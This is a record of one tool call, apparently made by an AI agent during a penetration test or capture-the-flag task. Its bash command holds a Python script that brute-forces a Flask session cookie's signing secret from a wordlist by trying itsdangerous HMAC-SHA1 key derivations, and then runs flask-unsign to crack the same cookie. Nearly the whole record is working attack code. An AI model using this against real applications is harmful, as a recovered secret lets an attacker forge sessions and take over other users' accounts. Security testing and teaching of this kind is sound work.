# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'EOF'\nimport hashlib, base64, hmac, itertools\ncookie = \"eyJ1c2VyX2lkIjoxMDAzMn0.aw0fTQ.mq7GbaKMm6zmPjTu0bAf-UNIIiI\"\npayload, ts, sig = cookie.split(\".\")\nbase = (payload + \".\" + ts).encode()\n\ndef derivers(key: bytes):\n    yield key\n    yield hmac.new(b\"flask-cookie-signature\", key, hashlib.sha1).digest()\n\ndef salts():\n    yield b\"cookie-session\"\n    yield b\"\"\n    yield b\"session\"\n\nwords = [l.strip() for l in open(\"/tmp/pentest/secrets.txt\") if l.strip()]\ntarget = sig\nfound = None\nn = 0\nfor w in words:\n    kw = w.encode()\n    for dk in derivers(kw):\n        for salt in salts():\n            key = salt + b\"signer\" if False else salt\n            # itsdangerous: signer key = derived_key; signature = base64(hmac(derived_key, value))\n            mac = hmac.new(dk, base, hashlib.sha1).digest()\n            s = base64.urlsafe_b64encode(mac).rstrip(b\"=\").decode()\n            n += 1\n            if s == target:\n                found = (w, \"sha1-hmac-direct\"); break\n        # flask derivation: key = hmac(salt, secret) for 'hmac' derivation with salt\n        for salt in [b\"cookie-session\"]:\n            dk2 = hmac.new(salt, kw, hashlib.sha1).digest()\n            mac = hmac.new(dk2, base, hashlib.sha1).digest()\n            s = base64.urlsafe_b64encode(mac).rstrip(b\"=\").decode()\n            n += 1\n            if s == target:\n                found = (w, \"flask-hmac-derivation\"); break\n        if found: break\n    if found: break\nprint(\"attempts:\", n, \"FOUND:\", found)\nEOF\nflask-unsign --unsign --cookie 'eyJ1c2VyX2lkIjoxMDAzMn0.aw0fTQ.mq7GbaKMm6zmPjTu0bAf-UNIIiI' --wordlist /tmp/pentest/secrets.txt --threads 8; echo exit=$?","timeout":60},"identifier":"manual_hmac_crack"}
```

